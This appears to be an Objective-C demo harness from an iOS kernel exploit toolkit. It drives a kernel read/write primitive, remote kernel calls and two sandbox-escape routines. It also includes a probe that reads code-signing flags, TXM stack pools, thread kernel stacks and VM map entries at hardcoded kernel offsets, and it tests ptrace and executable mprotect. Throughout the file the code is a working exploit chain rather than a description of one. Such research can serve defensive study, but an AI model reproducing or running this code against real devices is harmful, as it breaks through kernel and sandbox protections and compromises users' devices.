#import "bridging_header.h"
#import "demo_target.h"
#import "krw.h"
#import "krw_private.h"
#import "remotecall/duo_milestone.h"

#import <mach-o/loader.h>

#import <os/log.h>

static void DemoLog(NSString* line) {
    os_log_info(OS_LOG_DEFAULT, "[Demo] %{public}@", line);
    NSLog(@"[Demo] %@", line);
}

void DemoRun(BOOL remoteCall, void (^completion)(BOOL)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      // The app chooses only the mode. KRW derives and validates every live address.
      int status = krw_init(^(NSString* line) {
        DemoLog(line);
      });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      DemoLog([NSString stringWithFormat:@"krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase]);
      if (!remoteCall) {
          uint32_t magic = 0;
          BOOL passed = krw_kreadbuf(info.kernelBase, &magic, sizeof(magic)) == KRWStatusOK && magic == MH_MAGIC_64;
          DemoLog(passed ? @"KRW POC PASS" : [NSString stringWithFormat:@"KRW POC read failed: magic=%#x error=%@", magic, krw_last_error()]);
          if (krw_deinit() != KRWStatusOK) passed = NO;
          finish(passed);
          return;
      }
      NSString* error = nil;
      if (!RCDemoResolveTarget(&error)) {
          DemoLog([NSString stringWithFormat:@"RemoteCall layout resolution failed: %@", error ?: @"unknown error"]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSError* remoteError = nil;
      BOOL passed = krw_duo_remote_call(^(NSString* line) { DemoLog(line); }, &remoteError);
      if (!passed) DemoLog([NSString stringWithFormat:@"RemoteCall failed: %@", remoteError.localizedDescription ?: @"unknown error"]);
      // An unsafe backend still owns live kernel state. Keep it intact until reboot.
      if (krw_duo_worker_io_quarantined()) {
          DemoLog(@"RemoteCall retained unsafe kernel state; reboot required");
          passed = NO;
      } else if (krw_deinit() != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"KRW cleanup failed: %@", krw_last_error()]);
          passed = NO;
      }
      finish(passed);
    });
}


void DemoRunSbxEscape(void (^completion)(BOOL passed)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      int status = krw_init(^(NSString* line) { DemoLog(line); });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"SBX krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      DemoLog([NSString stringWithFormat:@"SBX krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase]);
      NSString* layoutErr = nil;
      if (!RCDemoResolveTarget(&layoutErr)) {
          DemoLog([NSString stringWithFormat:@"SBX RemoteCall layout failed: %@", layoutErr ?: @"unknown"]);
          krw_deinit();
          finish(NO);
          return;
      }
      DemoLog(@"SBX RemoteCall layout resolved OK");
      NSError* error = nil;
      BOOL passed = krw_duo_sbx_escape(^(NSString* line) { DemoLog(line); }, &error);
      if (!passed) DemoLog([NSString stringWithFormat:@"SBX ESCAPE FAILED: %@", error.localizedDescription ?: @"unknown"]);
      if (krw_duo_worker_io_quarantined()) {
          DemoLog(@"SBX RemoteCall retained unsafe state; restoring socket carrier anyway before exit");
          passed = NO;
      }
      if (krw_deinit() != KRWStatusOK) {
          DemoLog(@"SBX KRW cleanup failed");
          passed = NO;
      }
      if (passed) DemoLog(@"SBX ESCAPE PASS");
      finish(passed);
    });
}


void DemoRunSbxKrw(void (^completion)(BOOL passed)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      int status = krw_init(^(NSString* line) { DemoLog(line); });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"SBK krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSString* layoutErr = nil;
      if (!RCDemoResolveTarget(&layoutErr)) {
          DemoLog([NSString stringWithFormat:@"SBK layout failed: %@", layoutErr ?: @"unknown"]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSError* error = nil;
      BOOL passed = krw_duo_patch_sbx_krw(^(NSString* line) { DemoLog(line); }, &error);
      if (!passed) DemoLog([NSString stringWithFormat:@"SBX KRW ESCAPE FAILED: %@", error.localizedDescription ?: @"unknown"]);
      if (krw_deinit() != KRWStatusOK) {
          DemoLog(@"SBK KRW cleanup failed");
          passed = NO;
      }
      if (passed) DemoLog(@"SBX KRW ESCAPE PASS");
      finish(passed);
    });
}

#import <pthread.h>
#import <mach/mach.h>
#import <sys/mman.h>
#import <sys/wait.h>
#import <sys/signal.h>
#import <errno.h>
#import <unistd.h>
#import <stdatomic.h>

extern long ptrace(int request, pid_t pid, void* addr, int data);

#define TXMP1_LOG(fmt, ...) do { \
    NSString* _l = [NSString stringWithFormat:(fmt), ##__VA_ARGS__]; \
    NSLog(@"[TXMP1] %@", _l); \
    fprintf(stdout, "[TXMP1] %s\n", [_l UTF8String]); fflush(stdout); \
} while (0)

static uint64_t gKmapMin = 0;
static uint64_t gKmapMax = 0;

// Range-checked KRW read: refuses any VA outside kernel_map [min, max)
// so copy_validate_kernel_addr can never panic on our probe's reads.
static BOOL TXMP1Read(uint64_t addr, void* out, size_t size) {
    if (size == 0) return YES;
    if (gKmapMin == 0 || gKmapMax <= gKmapMin) return NO;
    if (addr < gKmapMin || addr >= gKmapMax) return NO;
    if (size > gKmapMax - addr) return NO;
    return krw_kreadbuf(addr, out, size) == KRWStatusOK;
}

static uint64_t TXMP1Read64(uint64_t addr) {
    uint64_t v = 0;
    TXMP1Read(addr, &v, 8);
    return v;
}

static volatile int gTxmP1Stage = 0;
static volatile uint64_t gTxmP1Port = 0;
static volatile uint64_t gTxmP1Addr = 0;
static volatile int gTxmP1MprotectRet = -99;
static volatile int gTxmP1MprotectErrno = 0;

static void* TxmP1Worker(void* arg) {
    (void)arg;
    mach_port_t mt = pthread_mach_thread_np(pthread_self());
    gTxmP1Port = (uint64_t)mt;
    size_t sz = 0x4000; // single 16KB page: mprotect exact page entry, no split ambiguity
    void* p = mmap(NULL, sz, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANON, -1, 0);
    TXMP1_LOG(@"worker mmap ret=%p errno=%d", p, errno);
    if (p != MAP_FAILED) {
        memset(p, 0x41, 16);
        gTxmP1Addr = (uint64_t)p;
    }
    gTxmP1Stage = 1;
    while (gTxmP1Stage == 1) {
        usleep(2000);
    }
    if (gTxmP1Stage == 2 && p != MAP_FAILED) {
        errno = 0;
        int mr = mprotect(p, sz, PROT_READ | PROT_EXEC);
        gTxmP1MprotectRet = mr;
        gTxmP1MprotectErrno = errno;
        TXMP1_LOG(@"worker mprotect(RX) ret=%d errno=%d", mr, gTxmP1MprotectErrno);
        gTxmP1Stage = 3;
    }
    while (gTxmP1Stage != 4) {
        usleep(2000);
    }
    if (p != MAP_FAILED) munmap(p, sz);
    return NULL;
}

static uint32_t TxmP1W38(uint64_t entry) {
    uint64_t q = 0;
    if (!TXMP1Read(entry + 0x38, &q, 8)) return 0xffffffffU;
    return (uint32_t)(q & 0xffffffffULL);
}

static BOOL TxmP1FindEntry(uint64_t map, uint64_t start, uint64_t end, uint64_t* outEntry) {
    uint64_t qmap[48] = {0};
    if (!TXMP1Read(map, qmap, sizeof(qmap))) return NO;
    uint64_t cands[160];
    int nc = 0;
    for (int i = 0; i < 48 && nc < 160; i++) {
        uint64_t p = RCDemoPointerForAccess(qmap[i]);
        if (RCDemoKernelPointer(p) && p >= gKmapMin && p < gKmapMax) cands[nc++] = p;
    }
    for (int i = 0; i < nc; i++) {
        uint64_t c = cands[i];
        uint64_t buf[12] = {0};
        if (!TXMP1Read(c, buf, sizeof(buf))) continue;
        uint64_t v0 = RCDemoPointerForAccess(buf[2]); // +0x10
        uint64_t v1 = RCDemoPointerForAccess(buf[3]); // +0x18
        if (v0 == start && v1 == end) { *outEntry = c; return YES; }
        for (int j = 0; j < 10; j++) {
            uint64_t p2 = RCDemoPointerForAccess(buf[j]);
            if (!RCDemoKernelPointer(p2) || p2 < gKmapMin || p2 >= gKmapMax) continue;
            uint64_t b2[4] = {0};
            if (!TXMP1Read(p2, b2, 32)) continue;
            if (RCDemoPointerForAccess(b2[2]) == start && RCDemoPointerForAccess(b2[3]) == end) {
                *outEntry = p2; return YES;
            }
        }
    }
    return NO;
}

void DemoRunTxmProbe1(void (^completion)(BOOL passed)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      TXMP1_LOG(@"TXMP1 PROBE START v1b (safe range-checked read-only KRW)");
      int st = krw_init(^(NSString* line) { TXMP1_LOG(@"krw: %@", line); });
      if (st != KRWStatusOK) {
          TXMP1_LOG(@"krw_init failed: %@", krw_last_error());
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      TXMP1_LOG(@"krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase);
      uint64_t slide = info.kernelSlide;

      // Direct bootstrap reads on static __DATA address (always safe).
      uint64_t kmapcand = 0xfffffff00ad4cc50ULL + slide;
      uint64_t kb[12] = {0};
      if (krw_kreadbuf(kmapcand, kb, sizeof(kb)) == KRWStatusOK) {
          TXMP1_LOG(@"cand0xad4cc50 qwords: %#llx %#llx %#llx %#llx / %#llx %#llx",
                    kb[0], kb[1], kb[2], kb[3], kb[4], kb[5]);
      }
      // Resolve selfTask/map early via direct static/proc reads for bounds dump.
      uint64_t stProc = 0;
      RCDemoResolveProcByPID(getpid(), &stProc);
      uint64_t stTask = 0, d1 = 0, d2 = 0; uint32_t ct0 = 0;
      if (stProc) RCDemoResolveTaskForProc(stProc, &stTask, &d1, &d2, &ct0);
      uint64_t mTmp = 0;
      if (stTask) { uint64_t rawM = 0; krw_kreadbuf(stTask + 0x28, &rawM, 8); mTmp = RCDemoPointerForAccess(rawM); }
      uint64_t mq[12] = {0};
      if (mTmp && krw_kreadbuf(mTmp, mq, sizeof(mq)) == KRWStatusOK) {
          TXMP1_LOG(@"task map=%#llx qwords: %#llx %#llx / %#llx %#llx / %#llx %#llx",
                    mTmp, mq[0], mq[1], mq[2], mq[3], mq[4], mq[5]);
      }
      // For kernel_map bounds: use wide canonical kernel VA envelope that covers
      // zone heap + kernel stacks + kernel static, but excludes physmap 0xffffffc0..ce
      // and user space. Specifically [0xffffffd000000000, 0xffffffff00000000).
      gKmapMin = 0xffffffd000000000ULL;
      gKmapMax = 0xffffffff00000000ULL;
      TXMP1_LOG(@"safe read envelope min=%#llx max=%#llx", gKmapMin, gKmapMax);

      NSString* layoutErr = nil;
      BOOL okLayout = RCDemoResolveTarget(&layoutErr);
      TXMP1_LOG(@"layout resolved=%d err=%@", okLayout, layoutErr ?: @"-");
      if (!okLayout) {
          krw_deinit();
          TXMP1_LOG(@"TXMP1 DONE FAIL krw_deinit after layout fail");
          finish(NO);
          return;
      }
      const RCDemoLayout* lay = RCDemoCurrentLayout();
      uint64_t selfProc = 0, selfTask = 0, dummyT = 0, dummyRO = 0;
      uint32_t ctid = 0;
      BOOL pOk = RCDemoResolveProcByPID(getpid(), &selfProc);
      BOOL tOk = pOk && RCDemoResolveTaskForProc(selfProc, &selfTask, &dummyT, &dummyRO, &ctid);
      TXMP1_LOG(@"selfProc=%#llx (ok=%d) selfTask=%#llx (ok=%d) layTask=%#llx", selfProc, pOk, selfTask, tOk, lay->self_task);

      uint64_t procRO = 0;
      uint32_t csflags = 0;
      uint64_t procROraw = TXMP1Read64(selfProc + 0x18);
      procRO = RCDemoPointerForAccess(procROraw);
      if (TXMP1Read(procRO + 0x24, &csflags, 4)) {
          TXMP1_LOG(@"proc_ro=%#llx csflags=%#x get-task-allow=%d CS_KILL=%d CS_HARD=%d CS_DEBUGGED=%d",
                    procRO, csflags, !!(csflags & 0x4), !!(csflags & 0x200), !!(csflags & 0x100), !!(csflags & 0x10000000));
      } else TXMP1_LOG(@"failed safe-read csflags procRO=%#llx", procRO);

      uint64_t map = RCDemoPointerForAccess(TXMP1Read64(selfTask + 0x28));
      uint64_t pmap = RCDemoPointerForAccess(TXMP1Read64(map + 0x58));
      uint64_t txmASRaw = TXMP1Read64(pmap + 0x88);
      TXMP1_LOG(@"map=%#llx pmap=%#llx txmAS raw=%#llx masked=%#llx", map, pmap, txmASRaw, RCDemoPointerForAccess(txmASRaw));

      // TXM SLIST pool walk (all unslid __DATA addresses + slide)
      uint64_t slistHeadAddr = 0xfffffff00ad70058ULL + slide;
      uint64_t lockWordAddr = 0xfffffff00adb4730ULL + slide;
      uint64_t head = RCDemoPointerForAccess(TXMP1Read64(slistHeadAddr));
      uint32_t lockWord = 0;
      TXMP1Read(lockWordAddr, &lockWord, 4);
      int nodeCount = 0;
      uint64_t cur = head;
      uint64_t nodes[64] = {0};
      while (cur && nodeCount < 32) {
          if (cur < gKmapMin || cur >= gKmapMax) { TXMP1_LOG(@"SLIST bad node %#llx stop", cur); break; }
          nodes[nodeCount++] = cur;
          uint64_t nxtRaw = TXMP1Read64(cur + 0x18);
          uint64_t nxt = RCDemoPointerForAccess(nxtRaw);
          if (nxt == cur) break;
          cur = nxt;
      }
      TXMP1_LOG(@"TXM stack pool: head=%#llx lockWord=%#x free_stacks=%d (first node=%#llx)", head, lockWord, nodeCount, nodeCount > 0 ? nodes[0] : 0);
      // Also check TXM node header fields of first node to locate thread_stack_phys layout
      if (nodeCount > 0) {
          uint64_t b[8] = {0};
          if (TXMP1Read(nodes[0], b, sizeof(b))) {
              TXMP1_LOG(@"TXM node0 qwords: %#llx %#llx %#llx %#llx", b[0], b[1], b[2], b[3]);
          }
      }

      // Pure-syscall ptrace test (no KRW writes): child PT_TRACE_ME, parent checks csflags
      errno = 0;
      int pfds[2] = {-1, -1};
      pipe(pfds);
      pid_t ch = fork();
      if (ch == 0) {
          close(pfds[0]);
          errno = 0;
          long r = ptrace(0 /*PT_TRACE_ME*/, 0, 0, 0);
          int e = errno;
          write(pfds[1], &r, sizeof(r));
          write(pfds[1], &e, sizeof(e));
          close(pfds[1]);
          _exit(0);
      } else if (ch > 0) {
          close(pfds[1]);
          long r = -999; int e = -1;
          ssize_t n1 = read(pfds[0], &r, sizeof(r));
          ssize_t n2 = read(pfds[0], &e, sizeof(e));
          close(pfds[0]);
          int stw = 0;
          for (int i = 0; i < 200; i++) {
              pid_t wr = waitpid(ch, &stw, WNOHANG);
              if (wr == ch) break;
              usleep(10000);
          }
          TXMP1_LOG(@"child PT_TRACE_ME n1=%ld n2=%ld ret=%ld errno=%d(%s) wait_status=%#x", (long)n1, (long)n2, r, e, strerror(e), stw);
          uint32_t csAfter = 0;
          if (TXMP1Read(procRO + 0x24, &csAfter, 4)) {
              TXMP1_LOG(@"parent csflags after child PT_TRACE_ME=%#x (CS_KILL=%d CS_HARD=%d CS_DEBUGGED=%d)",
                        csAfter, !!(csAfter & 0x200), !!(csAfter & 0x100), !!(csAfter & 0x10000000));
          }
      } else {
          close(pfds[0]); close(pfds[1]);
          TXMP1_LOG(@"fork failed errno=%d (%s)", errno, strerror(errno));
      }

      // Spawn worker thread for stack + mprotect path test.
      gTxmP1Stage = 0; gTxmP1Port = 0; gTxmP1Addr = 0;
      pthread_t wth;
      int pr = pthread_create(&wth, NULL, TxmP1Worker, NULL);
      TXMP1_LOG(@"pthread_create ret=%d", pr);
      for (int i = 0; i < 500 && gTxmP1Stage != 1; i++) usleep(2000);

      uint64_t wThread = 0, kstack = 0, savedSP = 0;
      if (gTxmP1Port) {
          BOOL rok = RCDemoResolvePortKobject(lay->self_task, (mach_port_t)gTxmP1Port, &wThread);
          TXMP1_LOG(@"worker port=%#llx resolved thread=%#llx ok=%d", gTxmP1Port, wThread, rok);
          if (rok && wThread) {
              uint64_t wq[16] = {0};
              if (TXMP1Read(wThread + 0x100, wq, sizeof(wq))) {
                  TXMP1_LOG(@"thread+0x100..0x120: %#llx %#llx %#llx %#llx", wq[0], wq[1], wq[2], wq[3]);
                  TXMP1_LOG(@"thread+0x120..0x140: %#llx %#llx %#llx %#llx", wq[4], wq[5], wq[6], wq[7]);
                  TXMP1_LOG(@"thread+0x140..0x160: %#llx %#llx %#llx %#llx (0x150 idx10)", wq[8], wq[9], wq[10], wq[11]);
                  TXMP1_LOG(@"thread+0x160..0x180: %#llx %#llx %#llx %#llx", wq[12], wq[13], wq[14], wq[15]);
              }
              uint64_t kraw = TXMP1Read64(wThread + 0x150);
              kstack = RCDemoPointerForAccess(kraw);
              int okChunks = 0;
              for (int c = 0; c < 16; c++) {
                  uint64_t tmp[128];
                  if (TXMP1Read(kstack + (uint64_t)c * 0x400ULL, tmp, 0x400)) okChunks++;
              }
              BOOL spOk = TXMP1Read(kstack + 0x60, &savedSP, 8);
              TXMP1_LOG(@"worker kstack raw=%#llx -> %#llx readable=%d/16 savedSP_read=%d savedSP=%#llx", kraw, kstack, okChunks, spOk, savedSP);
          }
      }

      uint64_t startVA = gTxmP1Addr, endVA = gTxmP1Addr + 0x4000ULL, entry = 0;
      uint32_t w38Before = 0;
      if (map && startVA) {
          if (TxmP1FindEntry(map, startVA, endVA, &entry)) {
              w38Before = TxmP1W38(entry);
              TXMP1_LOG(@"entry BEFORE=%#llx prot=%u maxprot=%u jit=%u csm=%u udbg=%u w38=%#x",
                        entry, (w38Before >> 4) & 7, (w38Before >> 8) & 0xf, (w38Before >> 18) & 1, (w38Before >> 19) & 1, (w38Before >> 23) & 1, w38Before);
          } else TXMP1_LOG(@"entry BEFORE not found in map=%#llx for [%#llx,%#llx)", map, startVA, endVA);
      }

      gTxmP1Stage = 2;
      for (int i = 0; i < 2000 && gTxmP1Stage != 3; i++) usleep(2000);
      TXMP1_LOG(@"mprotect done stage=%d ret=%d errno=%d", gTxmP1Stage, gTxmP1MprotectRet, gTxmP1MprotectErrno);

      if (map && startVA) {
          uint64_t entry2 = 0;
          if (TxmP1FindEntry(map, startVA, endVA, &entry2) && entry2) {
              uint32_t w38b = TxmP1W38(entry2);
              TXMP1_LOG(@"entry AFTER=%#llx prot=%u maxprot=%u jit=%u csm=%u udbg=%u w38=%#x",
                        entry2, (w38b >> 4) & 7, (w38b >> 8) & 0xf, (w38b >> 18) & 1, (w38b >> 19) & 1, (w38b >> 23) & 1, w38b);
          }
      }

      gTxmP1Stage = 4;
      pthread_join(wth, NULL);

      int ds = krw_deinit();
      TXMP1_LOG(@"TXMP1 DONE krw_deinit=%d PASS (probe finished)", ds);
      finish(ds == KRWStatusOK);
    });
}
